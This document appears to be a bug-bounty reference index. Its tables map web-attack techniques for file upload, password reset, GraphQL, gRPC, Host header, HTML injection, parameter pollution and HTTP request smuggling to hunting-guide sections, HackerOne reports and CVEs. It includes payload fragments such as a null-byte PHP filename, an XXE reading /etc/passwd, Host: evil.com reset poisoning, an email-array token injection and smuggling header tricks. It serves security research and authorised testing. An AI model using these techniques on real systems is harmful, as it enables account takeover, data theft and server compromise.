| Null-byte truncated extension | shell.php%00.png on legacy PHP | hunt-file-upload.md → Payload & Detection Patterns | H1 #2054184 (DoD) |
| PHP alternate extensions | .php5 .phtml .php7 .phar .inc .pht pass blacklist | hunt-file-upload.md → Payload & Detection Patterns | H1 #841397 (ExpressionEngine) |
| TinyMCE upload bypass RCE | old TinyMCE upload path; bypass → RCE | hunt-file-upload.md → Disclosed Report Citations | H1 #778629 (8x8) |
| SQLite JDBC + SSRF to Jolokia RCE | SSRF reaches internal Jolokia; JDBC gadget | hunt-file-upload.md → Disclosed Report Citations | H1 #1547877 (Aiven, Critical) |
| ImageTragick v2 Ghostscript %pipe% | post-processing pipeline; %!PS block inside image/jpeg | hunt-file-upload.md → Real Impact Examples | H1 #402362 (pixiv, Critical); CVE-2016-3714 |
| ExifTool DjVu annotation eval | valid DjVu renamed .jpg; content sniffed; eval'd as Perl | hunt-file-upload.md → Real Impact Examples | H1 #1154542 (GitLab); CVE-2021-22204 |
| ImageMagick profile-picture RCE | thumbnail/EXIF-strip pipeline; ImageMagick sink | hunt-file-upload.md → Disclosed Report Citations | H1 #135072 (HackerOne) |
| FFmpeg HLS SSRF + LFR | .m3u8 references internal URIs | hunt-file-upload.md → Disclosed Report Citations | H1 #1062888 (TikTok, 7.7); CVE-2017-9993 |
| SVG server-side SSRF via image xlink:href | SVG uploaded; server fetches internal metadata URL | hunt-file-upload.md → Disclosed Report Citations | H1 #223203 (Shopify) |
| SVG external resource load | SVG parser loads external resources | hunt-file-upload.md → Disclosed Report Citations | H1 #97501 (Shopify) |
| SVG stored XSS served inline | image/svg+xml served on app origin; script executes in viewer | hunt-file-upload.md → Crown Jewel Targets | H1 #130591 (Moneybird), #894876 (Nextcloud) |
| SVG as .png content-sniff XSS | SVG named .png; served image/svg+xml | hunt-file-upload.md → Bypass Techniques | H1 #998422 (Nextcloud), #880099 (GitLab) |
| HTML file stored XSS workspace takeover | HTML uploaded; served inline; privilege escalation | hunt-file-upload.md → Real Impact Examples | H1 #3115705 (Dust, 8.7) |
| SVG data URL stored XSS | SVG embedded as data URL | hunt-file-upload.md → Disclosed Report Citations | H1 #1276742 (Shopify) |
| PNG tEXt metadata XSS served text/html | tEXt chunk with script; served text/html | hunt-file-upload.md → Bypass Techniques | H1 #964550 (Shopify) |
| CSP bypass via file upload | uploaded HTML/JS defeats script-src 'self' when served from app origin | hunt-file-upload.md → Bypass Techniques | H1 #1380157 (Rocket.Chat) |
| SVG XML injection XXE | SVG with DOCTYPE/ENTITY reads file:///etc/passwd | hunt-file-upload.md → Payload & Detection Patterns | H1 #845832 (Lab45) |
| Stored XSS via filename | filename reflected unsanitized into HTML | hunt-file-upload.md → Disclosed Report Citations | H1 #1639919 (LY Corp), #406289 (WordPress) |
| Unicode filename XSS | homoglyph/unicode in filename bypasses checks | hunt-file-upload.md → Disclosed Report Citations | H1 #179695 (WordPress) |
| Oversize-upload error XSS | filename reflected in oversize error page | hunt-file-upload.md → Disclosed Report Citations | H1 #203515, #263109 (WordPress) |
| Attachment ownership IDOR | numeric attachment_ids swapped between accounts | hunt-file-upload.md → Real Impact Examples | H1 #2442008 (HackerOne, Critical 9.8) |
| Cross-user attachment injection | unauth POST attaches to another user's draft | hunt-file-upload.md → Crown Jewel Targets | H1 #419896 (HackerOne, 8.3) |
| Reporter design upload via Move to | reporters upload designs via "Move to" | hunt-file-upload.md → Disclosed Report Citations | H1 #1112297 (GitLab) |
| Logo theming arbitrary upload | admin logo upload accepts arbitrary files | hunt-file-upload.md → Disclosed Report Citations | H1 #155690 (Nextcloud) |
| Upload CSRF | cross-site form POST with no token | hunt-file-upload.md → Disclosed Report Citations | H1 #401483 (Chaturbate) |
| GIF pixel flood OOM | small GIF with huge dimensions exhausts worker | hunt-file-upload.md → Crown Jewel Targets | H1 #1620170 (Mattermost) |
| PHP multipart complexity DoS | malformed boundary headers → O(n^2) CPU | hunt-file-upload.md → Common Root Causes | CVE-2015-4024 |
| WordPress crop-image RCE | crop-image path traversal + file write | hunt-file-upload.md → Disclosed Report Citations | CVE-2019-8942, CVE-2019-9787 |
| Ghostscript SAFER bypass family | -dSAFER escapes; %pipe% RCE | hunt-file-upload.md → Bypass Techniques | CVE-2017-8291, CVE-2018-16509, CVE-2018-15910, CVE-2018-19475, CVE-2018-19477, CVE-2019-6116 |
| ImageMagick EPHEMERAL/MSL/LABEL/HTTP-FTP | coder variants: delete/move/read/SSRF | hunt-file-upload.md → Disclosed Report Citations | CVE-2016-3715, CVE-2016-3716, CVE-2016-3717, CVE-2016-3718 |
| Rack multipart tempfile no-feature write | POST any multipart file to ANY path (even 404); /tmp/RackMultipart<ts>-<rand>.<ext>; /proc/self/fd symlink feeds SQLite3::Database extensions: native .so load | hunt-file-upload.md → Common Root Causes | elttam Rails research |
| Filename-metadata traversal Startup-folder write | <input accept> tokens beginning with "." treated as extensions; Path.resolve keeps ../; parent must exist; .bat in Startup folder | hunt-file-upload.md → Real Impact Examples | H1 #3712279 (Burp Suite crawler) |
| ownCloud malicious file upload RCE | malicious file upload leads to RCE | hunt-file-upload.md → Disclosed Report Citations | H1 #84374 |
| Legal Robot RCE via upload | upload leads to RCE | hunt-file-upload.md → Disclosed Report Citations | H1 #116575 |
| ok.ru RCE via file upload | file upload leads to RCE | hunt-file-upload.md → Disclosed Report Citations | H1 #666716 |
| DoD unrestricted upload XSS/RCE | unrestricted upload; XSS & potential RCE | hunt-file-upload.md → Disclosed Report Citations | H1 #900179 |
| TikTok upload XSS ads.tiktok.com | XSS via file upload on ads.tiktok.com | hunt-file-upload.md → Disclosed Report Citations | H1 #1433125, #1577370 |
| Concrete CMS SVG HTML-embedding | SVG2 HTML-embedding upload | hunt-file-upload.md → Disclosed Report Citations | H1 #437863 |
| Xiaomi stored XSS insecure upload | stored XSS via insecure upload | hunt-file-upload.md → Disclosed Report Citations | H1 #882733 |
| LY Corp stored XSS SVG chat | stored XSS via SVG in chat.line.biz | hunt-file-upload.md → Disclosed Report Citations | H1 #3008878 |
| mopub upload XSS | upload XSS in app image uploading | hunt-file-upload.md → Disclosed Report Citations | H1 #97672 |
| Slack upload XSS Java applet | upload XSS via Java applet | hunt-file-upload.md → Disclosed Report Citations | H1 #97657 |
| Automattic FFmpeg HLS SSRF LFR | SSRF + local file disclosure via FFmpeg HLS | hunt-file-upload.md → Disclosed Report Citations | H1 #237381 |

---

## Forgot Password

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Reset token brute-force with status/length oracle | no rate limit; valid token 200/4378 bytes vs invalid 302/1525 bytes | hunt-forgot-password.md → Real Impact Examples | H1 #17512 |
| Temp password disclosed in reset flow response | forgot-password returns temporary password in response instead of email | hunt-forgot-password.md → Real Impact Examples | H1 #2194928 |
| Session-param swap 0-click ATO | AMP_d0cf3ed24c / deviceId / userId / JWT substitutable between flows | hunt-forgot-password.md → Real Impact Examples | H1 #2831902 |
| Old-email reset link survives email change | reset link to old email still valid after account email updated | hunt-forgot-password.md → Real Impact Examples | H1 #22203 |
| Blind NoSQLi reset token lookup | req.query.t / req.body.email passed to Mongo findOne; $regex per-char guess | hunt-forgot-password.md → Real Impact Examples | H1 #386807 |
| Knowledge-based recovery verbose oracle | SSAN + mother's maiden name; differential errors; brute-force | hunt-forgot-password.md → Real Impact Examples | H1 #2748003 |
| Homoglyph/puny-code collation-cast 0-click reset | SMTP treats odd-à as different mailbox; MySQL *_ci casts to ASCII; mailer uses submitted address not DB row | hunt-forgot-password.md → Real Impact Examples | Voorivex blog; ~$50k across programs |
| Email-array injection reset token | {"email":["victim","attacker"]} mails same token to both | hunt-forgot-password.md → Common Root Causes | H1 #1175081 |
| Password-set not bound to session | email parameter fully controls target account | hunt-forgot-password.md → Disclosed Report Citations | H1 #1058015 |
| Passwordless-signup no OTP | unauthenticated /rt/users/passwordless-signup accepts phoneNumberE164 + newPassword, state=CREATE_NEW_PASSWORD | hunt-forgot-password.md → Disclosed Report Citations | H1 #143717 |
| Username+password-only reset | reset completes with POST {"Username","Password"} only; no email/token | hunt-forgot-password.md → Disclosed Report Citations | H1 #566811 (DoD) |
| Reset-session cookie not invalidated | reset-session cookie survives password change; re-trigger on shared computer | hunt-forgot-password.md → Disclosed Report Citations | H1 #1004536 |
| Unencrypted SMTP reset transport | no STARTTLS; MITM reads reset link | hunt-forgot-password.md → Disclosed Report Citations | H1 #173251 |
| Predictable token one-character mutation | used email-confirmation token revived by changing one char; link auto-signs in | hunt-forgot-password.md → Disclosed Report Citations | H1 #1817214 |
| No rate limit on forgot password | repeated reset requests all succeed without 429/lockout | hunt-forgot-password.md → Disclosed Report Citations | H1 #1059758, #271533 |
| Referer leak of reset URL | reset page loads third-party pixels; no Referrer-Policy; token in Referer | hunt-forgot-password.md → Disclosed Report Citations | H1 #209352 |
| Username enumeration via reset response diff | valid vs invalid email differ in message/status/length | hunt-forgot-password.md → Crown Jewel Targets | - |

---

## GraphQL

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Node-interface IDOR via base64 GID | node(id:) accepts encoded PK; flip trailing integer; cross-tenant read | hunt-graphql.md → Step-by-Step Hunting Methodology | H1 #447930, #2207248, #781150 |
| Field-level authz gap sensitive scalars | low-priv role queries pin/balance/email/privateComment via resolver | hunt-graphql.md → Crown Jewel Targets | H1 #1091303, #417170, #528940, #972355, #985124, #978143, #489146 |
| No-access collaborator LiveView | "No Access" collaborator runs LiveView query; billing/settings leak | hunt-graphql.md → Disclosed Report Citations | H1 #409973 |
| Internal admin GraphQL on shared host | staff ops endpoint /admin/internal/web/graphql/core reachable low-priv | hunt-graphql.md → Crown Jewel Targets | H1 #1350095, #423388 |
| shopApps private apps leak | /<ID>/users/api shopApps(first:10000) returns isPrivate apps | hunt-graphql.md → Disclosed Report Citations | H1 #1085332 |
| Namespace parity gap | namespace query returns private data REST/UI withhold | hunt-graphql.md → Disclosed Report Citations | H1 #614355 |
| system:system notes parity gap | private notes hidden in UI/REST still returned by GraphQL notes connection | hunt-graphql.md → Disclosed Report Citations | H1 #633001 |
| ActiveResource GID param injection | unencoded resource id injects ? + params into internal Payments REST call | hunt-graphql.md → Disclosed Report Citations | H1 #800231 |
| Mutation edit any user's License | change id on own License/Certification mutation; delete another user's | hunt-graphql.md → Disclosed Report Citations | H1 #2122671 |
| Twitter ListMembers snowflake IDOR | ListMembers accepts arbitrary listId; private list membership readable | hunt-graphql.md → Disclosed Report Citations | H1 #885539 |
| Deleted-file resurrection via team attachments | team(handle:){attachments} returns long_lasting_url after file removed | hunt-graphql.md → Disclosed Report Citations | H1 #1132606 |
| Type-confused mutation cross-object destroy | destroySnippet with DiffNote GID; DiffNote#repository wipes project | hunt-graphql.md → Real Impact Examples | H1 #858671 |
| CVE-request state-machine mutation | updateCveRequest edits states UI forbids | hunt-graphql.md → Disclosed Report Citations | H1 #813300 |
| fileCopy cross-store asset copy | undocumented fileCopy copies assets from different store | hunt-graphql.md → Disclosed Report Citations | H1 #981472 |
| X-Auth-Token outlives logout | captured GraphQL mutation replayable after sign-out / session expiry | hunt-graphql.md → Disclosed Report Citations | H1 #283847 |
| Revoke session mutation replay | after Revoke session, captured GraphQL still returns bounties/payment | hunt-graphql.md → Disclosed Report Citations | H1 #417382 |
| Deactivated user still queries | disabled account token still serves GraphQL; REST 403 vs GraphQL 200 | hunt-graphql.md → Real Impact Examples | H1 #1192460 (GitLab), #608656 |
| Client-trusted min_bounty | UpdateInvitationPreferencesMutation trusts client-supplied min_bounty | hunt-graphql.md → Disclosed Report Citations | H1 #981036 |
| Private-program existence oracles | industry/vpn_suspended/report_sources/remaining_reports/FEATURE_GATED absence | hunt-graphql.md → Crown Jewel Targets | H1 #707406, #715192, #770209, #350964, #347937 |
| Whitelisted hackers total_count | team(handle:){whitelisted_hackers{total_count}} any program | hunt-graphql.md → Disclosed Report Citations | H1 #342978 |
| team_member_groups permission leak | team_member_groups{id,name,permissions} any program | hunt-graphql.md → Disclosed Report Citations | H1 #343464 |
| Payment transactions total_count | payment_transactions{total_count} readable non-members | hunt-graphql.md → Disclosed Report Citations | H1 #707433 |
| Hidden report counts without_scope | reports(without_scope:true){total_count count_by_severity} | hunt-graphql.md → Payload & Detection Patterns | H1 #389600 |
| Aggregation leak private handles | aggs{terms{field:"handle"}} on search buckets private team handles | hunt-graphql.md → Real Impact Examples | H1 #1838329 |
| Filter _or secure-schema bypass | second _or clause queries raw column; leaks soft_launched state | hunt-graphql.md → Payload & Detection Patterns | H1 #645299 |
| Order-by Jira status oracle | order_by:{field:jira_status} changes total_count vs order_by id | hunt-graphql.md → Payload & Detection Patterns | H1 #955286 |
| Deprecated nodes still resolvable | introspection deprecated Report/Team still queryable at root | hunt-graphql.md → Disclosed Report Citations | H1 #291531 |
| addReportParticipant email oracle | addReportParticipant on any Report GID returns invitation email | hunt-graphql.md → Disclosed Report Citations | H1 #792927 |
| Introspection enabled production | full schema disclosure via __schema | hunt-graphql.md → Disclosed Report Citations | H1 #1132803, #2886723 |
| WS introspection bypass | WebSocket start message answers introspection HTTP blocks | hunt-graphql.md → Disclosed Report Citations | H1 #862835 |
| Shopify cloud internal app | blanket introspection of shopifycloud domains; allLocations internal data | hunt-graphql.md → Disclosed Report Citations | H1 #419883 |
| Negative-cost rate-limit refill | first:-N produces negative query cost; refills leaky-bucket budget | hunt-graphql.md → Real Impact Examples | H1 #481518 |
| Alias-batching cost DoS | verifyAccountRecoveryPhoneNumber aliased N times; serial ~8s each | hunt-graphql.md → Disclosed Report Citations | H1 #3287208 |
| SSRF via resolver URL arg | allTicks(source:"<attacker-url>") server-side GET | hunt-graphql.md → Disclosed Report Citations | H1 #1864188 |
| SQLi via query-string param | embedded_submission_form_uuid flows to raw SQL; pg_sleep stacked | hunt-graphql.md → Disclosed Report Citations | H1 #435066 |
| ReDoS via regex-echo string arg | null byte reveals regex; catastrophic backtracking bomb in search(q:) | hunt-graphql.md → Disclosed Report Citations | H1 #1000567 |

---

## gRPC

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Server reflection enabled production | grpc.reflection.* present; unauthenticated schema dump | hunt-grpc.md → Crown Jewel Targets | - |
| Missing per-method auth / gateway-only | internal services internet-reachable; streaming auth handshake not per-message | hunt-grpc.md → Crown Jewel Targets | - |
| Plaintext gRPC h2c exposure | cleartext HTTP/2; authorization metadata sniffable | hunt-grpc.md → Crown Jewel Targets | - |
| h2c smuggling through reverse proxy | Upgrade: h2c / HTTP2-Settings forwarded; deny-lists/WAF/path ACLs bypassed after 101 | hunt-grpc.md → Real Impact Examples | BishopFox h2csmuggler |
| gRPC-Web CORS reflection | Access-Control-Allow-Origin reflects arbitrary Origin with credentials; grpc-status/grpc-message exposed | hunt-grpc.md → Gate 0 Validation | - |
| JSON transcoder unauth REST | google.api.http annotations expose RPCs as plain REST without auth | hunt-grpc.md → Crown Jewel Targets | - |
| gRPC-Go :path slash-less authz bypass | slash-less :path routes to handler; canonical deny rules never match | hunt-grpc.md → Real Impact Examples | CVE-2026-33186 (CVSS 9.1) |
| HTTP/2 Rapid Reset | stream reset flood exhausts server resources | hunt-grpc.md → Crown Jewel Targets | CVE-2023-44487 (exploited in the wild) |
| HPACK desync smuggling | gRPC-Go HPACK desync → request smuggling | hunt-grpc.md → Disclosed Report Citations | CVE-2023-32731 |
| Node.js HTTP/2 unknownProtocol DoS | unknownProtocol resource exhaustion | hunt-grpc.md → Disclosed Report Citations | H1 #1043360; CVE-2021-22883 |
| Node.js CONTINUATION crash | CONTINUATION frames + TCP close race in ~Http2Session() | hunt-grpc.md → Real Impact Examples | H1 #2319584, #2453328; CVE-2024-27983 |
| gRPC C-core TCP DoS | C-core TCP connection handling | hunt-grpc.md → Disclosed Report Citations | CVE-2023-4785 |
| Envoy HTTP/2 codec DoS | codec parsing DoS | hunt-grpc.md → Disclosed Report Citations | CVE-2021-32781 |
| protobuf-java UnknownFieldSet recursion | recursion DoS via UnknownFieldSet | hunt-grpc.md → Disclosed Report Citations | CVE-2021-22569 |
| protobuf MessageSet parsing DoS | MessageSet parsing resource exhaustion | hunt-grpc.md → Disclosed Report Citations | CVE-2022-1941 |
| protobuf-go protojson infinite loop | protojson infinite loop | hunt-grpc.md → Disclosed Report Citations | CVE-2024-24786 |
| curl :scheme=https over h2c cache poisoning | non-authoritative :scheme over h2c → HTTPS cache-key poisoning | hunt-grpc.md → Disclosed Report Citations | H1 #3630310 |
| stripe-cli insecure local gRPC server | insecure local gRPC server in stripe-cli | hunt-grpc.md → Disclosed Report Citations | H1 #1369191 |
| Blind service enumeration via error oracle | UNIMPLEMENTED "unknown service" vs "unknown method" vs UNAUTHENTICATED | hunt-grpc.md → Attack Surface Signals | - |
| Mass-assignment via unknown protobuf fields | set hidden fields from reflected schema (is_admin, internal_notes) on write RPCs | hunt-grpc.md → Bypass Techniques | - |
| protobuf-java null-char dereference | null-char dereference DoS | hunt-grpc.md → Disclosed Report Citations | CVE-2021-22570 |
| protobuf-java binary parsing DoS | binary parsing resource exhaustion | hunt-grpc.md → Disclosed Report Citations | CVE-2022-3171 |

---

## Host Header

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Password reset poisoning Host | server builds reset link from Host; Host: evil.com; victim's reset link points at attacker | hunt-host-header.md → Crown Jewel Targets | H1 #1108874 (DoD), #791293 (Endless Group), #1679969 (DoD), #281575 (Mavenlink), #226659 (Concrete CMS) |
| Cache poisoning via unkeyed X-Forwarded-Host | CDN caches response poisoned with attacker Host/XFH; redirect/phishing served to all | hunt-host-header.md → Real Impact Examples | H1 #409370, #158482, #157465 |
| Broken-port redirect cache DoS | Host: www.target:123 poisons cached redirect | hunt-host-header.md → Disclosed Report Citations | H1 #409370 (HackerOne) |
| Cloudflare Origin Rules CRLF host_header | newlines in host_header action → request smuggling + cache poisoning | hunt-host-header.md → Disclosed Report Citations | H1 #1575912; CVE-2025-12543 |
| Forwarded host= override | Forwarded: host=evil.com redirects to attacker; no trusted-proxy allowlist | hunt-host-header.md → Disclosed Report Citations | H1 #2627221 (RubyGems) |
| X-Forwarded-Host XSS / content spoof | XFH reflected into page unencoded | hunt-host-header.md → Disclosed Report Citations | H1 #1392935 (Omise) |
| Host header pivot via override headers | direct Host 403; pivot through XFH/Forwarded/X-Host to reach sink | hunt-host-header.md → Disclosed Report Citations | H1 #1072277 (Logitech) |
| Staging Host open redirect | changing Host on staging site redirects | hunt-host-header.md → Disclosed Report Citations | H1 #2828499 (Localize) |
| Blank Host internal hostname disclosure | blank Host on Apache returns default vhost with internal EC2 name | hunt-host-header.md → Real Impact Examples | H1 #548094 (Ping Identity) |
| Duplicate Host header injection | two Host: lines; 301 Location: attacker-host | hunt-host-header.md → Disclosed Report Citations | H1 #13286 (IRCCloud) |
| Host-based logout redirect | changing Host changes logout redirect (third-party integration) | hunt-host-header.md → Disclosed Report Citations | H1 #954402 (Dropcontact) |
| X-Forwarded-Host DNS cache poisoning | infra trusted XFH | hunt-host-header.md → Disclosed Report Citations | H1 #487 |
| Host open redirect activation/OTP | Host influences activation/OTP/payment flows | hunt-host-header.md → Disclosed Report Citations | H1 #1098948 (Kartpay) |
| QA host header injection | QA host injection | hunt-host-header.md → Disclosed Report Citations | H1 #2076786 (inDrive) |
| CTFd Host validation failure | fails to validate Host → phishing, reset poisoning, cache poisoning | hunt-host-header.md → Disclosed Report Citations | CVE-2025-23001 |
| curl custom Host cookie leak | custom Host used for cookie matching; cross-origin cookie leak/injection | hunt-host-header.md → Disclosed Report Citations | H1 #3516878 |
| Trailer-merge Host injection TR.MRG | host: / XFH in trailer of chunked request; edge vhost-checked only header block; backend merges per RFC 9112 §7.1.2 → poisoned reset email | hunt-host-header.md → Real Impact Examples | Trailing Danger (sebsrt.xyz) |
| Trailer XFF ACL bypass | trailer X-Forwarded-For: 127.0.0.1; HAProxy req.fhdr vs fasthttp merge; 403→200 | hunt-host-header.md → Real Impact Examples | Trailing Danger; lighttpd CVE-2025-12642 |
| Absolute-URL cache poisoning | request-target as absolute URL; cache keys on path, app reads Host | hunt-host-header.md → Step-by-Step Hunting Methodology | - |
| Allowlist suffix/bypass forms | trailing dot, target.com.evil.com, @, #, port confusion | hunt-host-header.md → Bypass Techniques | - |

---

## HTML Injection

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| PDF-export HTML injection → LFI | company name / field rendered by PDF generator; iframe src=file:// | hunt-html-injection.md → Real Impact Examples | H1 #809819 (Visma) |
| Email-rendering HTML injection name/subject | transaction/confirmation email; name/subject/first-last interpolated into template | hunt-html-injection.md → Crown Jewel Targets | H1 #3556892 (PortSwigger), #1581499, #1374017, #220009 (Marketo), #3357036 (Nextcloud Mail) |
| Reflected HTML injection search parameter | GET param reflected verbatim into results page | hunt-html-injection.md → Real Impact Examples | H1 #2587101, #2061049 (Mars) |
| HTML injection → data theft exfiltration | injected img/link/iframe fetches to attacker server | hunt-html-injection.md → Real Impact Examples | H1 #110578 |
| HTML injection → reflected XSS WAF bypass | onauxclick uncommon event; wrapped-identifier argument form | hunt-html-injection.md → Real Impact Examples | H1 #743345 (Eternal) |
| Marketo form sanitizer failure lead emails | third-party embed form input unsanitized; HTML executes in lead emails | hunt-html-injection.md → Real Impact Examples | H1 #220009 |
| Nextcloud Mail subject stored HTMLi CSP-blocked | subject stored; CSP blocks script; stands alone as Medium HTMLi | hunt-html-injection.md → Real Impact Examples | H1 #3357036; CVE-2025-66514 |
| Subdomain HTML injection → XSS | reflectable param on stale subdomain | hunt-html-injection.md → Crown Jewel Targets | H1 #874228 (DoD) |
| Coinbase apps review HTMLi | apps user review | hunt-html-injection.md → Disclosed Report Citations | H1 #104543 |
| H1 Triage Wizard extension HTMLi | extension questionnaire modal; chrome context | hunt-html-injection.md → Real Impact Examples | H1 #1874260 |
| Limited-HTMLi OAuth token leak via referrerpolicy | DOMPurify keeps img/style/meta only; inject referrerpolicy=unsafe-url; full Referer incl code/token | hunt-html-injection.md → Crown Jewel Targets | Voorivex blog (stealingoauthtoken lineage) |
| Link preload response header token leak | Link response header with rel=preload; as=image; referrerpolicy=unsafe-url; Chrome applies on sub-resource | hunt-html-injection.md → Payload & Detection Patterns | Voorivex blog |
| CSS exfil limited-HTMLi style-only | DOMPurified style only; sequential @import + html:has matchers | hunt-html-injection.md → Bypass Techniques | - |
| GitLab code-flow HTML injection | vulnerability code-flow display | hunt-html-injection.md → Disclosed Report Citations | CVE-2025-8405 |
| Nextcloud search UI circle display name HTMLi | circle display name in search UI | hunt-html-injection.md → Disclosed Report Citations | CVE-2023-48301 |
| react-admin RichTextField XSS | dangerouslySetInnerHTML sink | hunt-html-injection.md → Disclosed Report Citations | CVE-2023-25572 |

---

## HTTP Param Pollution

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| CDN query-string sort redirect XSS | Cloudflare Query String Sort reorders dup url; backend validates one; React renders other | hunt-http-param-pollution.md → Real Impact Examples | H1 #293689 |
| Semicolon iframe param pollution | raw ; in reflected gh_jid injects for=; loads attacker Greenhouse form | hunt-http-param-pollution.md → Real Impact Examples | H1 #298265 |
| Stale Greenhouse JS iframe pollution | bundled old Greenhouse JS builds iframe from location; &for= loads external forms | hunt-http-param-pollution.md → Real Impact Examples | H1 #335339 (Slack) |
| Social share button param pollution | share buttons from location.href; &u= pollutes generated link | hunt-http-param-pollution.md → Real Impact Examples | H1 #105953 |
| IRCCloud badges parameter pollution XSS | repeated parameter different result; leveraged into XSS | hunt-http-param-pollution.md → Disclosed Report Citations | H1 #150083 |
| ASP.NET comma-concat SQLi split | value=select 1&value=2,3 from table; ModSecurity inspects each; backend concatenates | hunt-http-param-pollution.md → Crown Jewel Targets | - |
| PHP last-wins SQLi split | id=1&id=UNION SELECT; WAF checks first; PHP takes last | hunt-http-param-pollution.md → Crown Jewel Targets | - |
| OTP/reset delivery email split | email=victim&email=attacker; verification reads first; delivery sends second | hunt-http-param-pollution.md → Crown Jewel Targets | - |
| Server-side parameter pollution SSPP | %26 injects params; %23 truncates; brute-force hidden fields | hunt-http-param-pollution.md → Crown Jewel Targets | - |
| OAuth duplicate code/state/redirect_uri | IdP keeps whole redirect_uri; callback has two code values | hunt-http-param-pollution.md → Crown Jewel Targets | RFC 9700 (OAuth 2.0 BCP) |
| Shilpi userid dup-param IDOR | multiple userid params in API body; unauthorized access other users | hunt-http-param-pollution.md → Disclosed Report Citations | CVE-2024-47651 |
| express-param extra/duplicate mishandling | fetchParams.js mishandles extra parameters | hunt-http-param-pollution.md → Disclosed Report Citations | CVE-2017-20160 |
| Mass-assignment dup is_admin/role | duplicate is_admin/role/api_key; auth-check never saw the write value | hunt-http-param-pollution.md → Crown Jewel Targets | - |

## HTTP Smuggling

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| CL.TE space-before-colon TE | `Transfer-Encoding : chunked` (space before colon); FE ignores TE, uses CL; absolute-URI smuggle → cookie/token redirect | hunt-http-smuggling.md → Crown Jewel Targets | H1 #737140 |
| CL.TE tab-after-colon | `Transfer-Encoding:\tchunked` (tab after colon); FE rejects TE, uses CL | hunt-http-smuggling.md → Payload & Detection Patterns | H1 #771666 |
| CL.TE leading-space TE line | TE line prefixed with a space; FE ignores TE | hunt-http-smuggling.md → Payload & Detection Patterns | H1 #753939 |
| TE.CL classic | FE honors TE chunked, BE honors CL; leftover body bytes become next request | hunt-http-smuggling.md → Payload & Detection Patterns | H1 #740037 |
| TE.TE duplicate TE | two TE headers, second garbage; FE rejects set falls back to CL, BE honors first | hunt-http-smuggling.md → Payload & Detection Patterns | H1 #867577 |
| Transfer-Encoding: identity second TE | second TE=identity; FE uses CL; smuggle X-Forwarded-Host/Proto → persistent cache poisoning | hunt-http-smuggling.md → Crown Jewel Targets | H1 #919175 |
| CL.0 body-on-zero-CL | CL: 0 on request carrying a body; FE forwards body, BE ignores body | hunt-http-smuggling.md → Payload & Detection Patterns | H1 #1943608 |
| 30s/504 time-delay oracle | BE waits ~30s for chunk terminator after poisoned socket; definitive desync witness | hunt-http-smuggling.md → Real Impact Examples | H1 #713285 |
| Absolute-URI 301 credential weapon | backend 301s attacker absolute-URI; victim Cookie/X-Access-Token forwarded to Collaborator | hunt-http-smuggling.md → Crown Jewel Targets | H1 #737140, H1 #771666 |
| WAF-blind unlogged smuggled requests | multi-vendor parser quirks; smuggled path invisible to WAF + unlogged; SSRF enabler | hunt-http-smuggling.md → Real Impact Examples | H1 #648434 |
| 0.CL implicit-zero deadlock | empty `Content-Length:` value; FE hides empty CL, BE waits for body → 504 | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| IIS reserved-name early-response gadget | `/con` `/nul` `/aux` `/prn` `/com1` on IIS; BE responds before body read, breaks 0.CL deadlock | hunt-http-smuggling.md → Bypass Techniques | - |
| Double-desync 0.CL→CL.0 | FE appends headers at end of header block; smuggle before insertion point; 0cl-find-offset.py | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| Vanilla Expect 0.CL | `Expect: 100-continue` on staging-class host; FE forgets body still needed after non-100 BE reply | hunt-http-smuggling.md → Crown Jewel Targets | - |
| Obfuscated Expect 0.CL RQP | `Expect: y 100-continue`; multi-tenant low-traffic host; persist until another user's response arrives | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| Vanilla Expect CL.0 RQP | `Expect: 100-continue` on CDN edge; CL.0 stream of other sites' responses incl. JWTs | hunt-http-smuggling.md → Crown Jewel Targets | - |
| Obfuscated Expect CL.0 CDN | folded `Expect:\n100-continue`; serves arbitrary content to users of hosted domains | hunt-http-smuggling.md → Payload & Detection Patterns | CVE-2025-32094 |
| V-H masked-Host CL.0 | masked Host (`Host : foo` / `Xost: foo`) visible to FE, hidden from BE; prefer CL.0 over TE | hunt-http-smuggling.md → Bypass Techniques | - |
| H-V IIS behind AWS ALB | ALB misses malformed Host, IIS sees it; H2.TE bypasses Desync Guardian; AWS unpatched | hunt-http-smuggling.md → Crown Jewel Targets | - |
| Expect response-header-removal bypass | second header block after 100 Continue leaks FE-stripped banners/IDs | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| H2.CL / H2.TE | HTTP/2 client + HTTP/1.1 origin; downgrader copies CL/TE instead of recomputing | hunt-http-smuggling.md → Crown Jewel Targets | - |
| H2.0 Cloudflare internal desync | H2→H1→H2 rewriting internal to CDN; cache-poisoned redirect hit third-party sites | hunt-http-smuggling.md → Real Impact Examples | - |
| HTTP/2 request tunnelling | per-client backend keep-alive; `FOO\r\n\r\n` probe → embedded HTTP/1.x in H2 body; bypass WAF/ACL/XFF rewrite | hunt-http-smuggling.md → Crown Jewel Targets | - |
| Azure Front Door connection-locked smuggle | FE connection locking kills cross-user poison but not tunnelling; prefix smuggle + own-response | hunt-http-smuggling.md → Real Impact Examples | - |
| TERM.EXT chunk-ext \n | illegal `\n` after `;` in chunk-ext; FE treats as terminator, BE as ext content | hunt-http-smuggling.md → Payload & Detection Patterns | CVE-2024-53868 |
| EXT.TERM chunk-ext \n mirror | FE treats `\n` after `;` as ext content, BE as terminator | hunt-http-smuggling.md → Payload & Detection Patterns | CVE-2025-22871 |
| TERM.SPILL oversized chunk | spill after chunk body treated as terminator by FE, junk by BE | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| SPILL.TERM 2-byte terminator | spill ignored by FE; BE treats any 2 bytes (e.g. `\rX`) as CRLF | hunt-http-smuggling.md → Payload & Detection Patterns | CVE-2025-4600, CVE-2025-43859, CVE-2025-29904 |
| 1-byte/2-byte overread | 2-byte-skip parser (h11/uHTTPd/older llhttp) + lone-\n parser; corrupts next chunk size | hunt-http-smuggling.md → Common Root Causes | - |
| TRAIL.TERM | FE ignores lone `\n` in trailer; BE treats as terminator; theoretical | hunt-http-smuggling.md → Payload & Detection Patterns | - |
